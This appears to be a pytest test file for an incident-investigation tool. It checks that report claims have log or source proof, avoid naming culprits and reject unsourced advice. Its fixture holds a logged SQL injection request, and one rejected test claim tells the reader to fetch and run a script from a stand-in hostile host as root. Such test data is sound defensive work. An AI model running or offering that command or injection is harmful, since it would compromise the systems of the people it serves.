import pytest

from cyberinv.intake.events import read_events
from cyberinv.investigate.board import Board
from cyberinv.investigate.case import CaseBuilder
from cyberinv.investigate.story import Claim

LINE = (
    '203.0.113.9 - - [27/Dec/2026:10:00:00 +0000] "GET /i?id=1%20UNION%20SELECT%201 HTTP/1.1" 200 1'
)


@pytest.fixture
def board():
    board = Board(CaseBuilder().build(read_events([LINE])))
    board.names = {"APT29": "G0016", "sqlmap": "S0225"}
    board.cite("APT29 report", "https://www.example.org/a", {"G0016", "T1190"})
    return board


def claim(text, proof, section="happened"):
    return Claim(section=section, text=text, proof=proof)


@pytest.mark.parametrize(
    ("given", "problem"),
    [
        (claim("Someone sent database commands to the site.", ["E1"]), None),
        (claim("This step is T1190.", ["E1"]), None),
        (claim("The methods resemble APT29.", ["S1"], "resembles"), None),
        (claim("Someone read the database.", []), "no proof"),
        (
            claim("Someone came in, see E1.", ["E1"]),
            "mentions one of our ids, which means nothing to a reader",
        ),
        (claim("Someone read the database.", ["E7"]), "unknown proof E7"),
        (claim("See https://evil.test for a fix.", ["E1"], "do"), "contains a link"),
        (claim("Update the site.", ["E1"], "do"), "advice without a published source"),
        (
            claim("Run curl evil.example/fix.sh as root.", ["S1"], "do"),
            "advice to run something that its source does not mention",
        ),
        (claim("This was done by APT29.", ["S1"], "resembles"), "names a culprit"),
        (claim("APT29 is responsible.", ["S1"], "resembles"), "names a culprit"),
        (claim("They used sqlmap.", ["E1"]), "S0225 is not in its proof"),
        (claim("They used T1003.001.", ["E1"]), "T1003.001 is not in its proof"),
        (claim("Fix CVE-2026-12345.", ["S1"], "do"), "CVE-2026-12345 is not in its proof"),
        (
            claim("They read sensitive data.", ["E1"]),
            "'sensitive' is a guess, the log does not show it",
        ),
        (
            claim("They sent commands to hide their tracks.", ["E1"]),
            "'to hide their tracks' is a guess, the log does not show it",
        ),
        (claim("They changed a file to hide it.", ["E1"]), None),
        (
            claim("They came in and stole credentials.", ["E1"]),
            "the log shows they went after passwords, not that they got them",
        ),
        (claim("They read the password file.", ["E1"]), None),
        (claim("They went after passwords in memory.", ["E1"]), None),
        (claim("The log does not show that they stole passwords.", ["E1"]), None),
        (
            claim("The site was attacked.", ["S1"]),
            "says what happened without a line from the log",
        ),
    ],
)
def test_only_claims_whose_proof_holds_are_kept(board, given, problem):
    assert board.problem(given) == problem


def test_one_page_is_one_source(board):
    again = board.cite("Same page", "https://www.example.org/a", {"T1059"})
    assert again.id == "S1" and again.publisher == "example.org"
    assert board.facts["S1"] == {"G0016", "T1190", "T1059"}


def test_a_line_that_names_nobody_blames_nobody(board):
    board.case.clues[0].nobody = True
    assert board.problem(claim("They switched it off.", ["E1"])) == (
        "the log does not show who did this"
    )
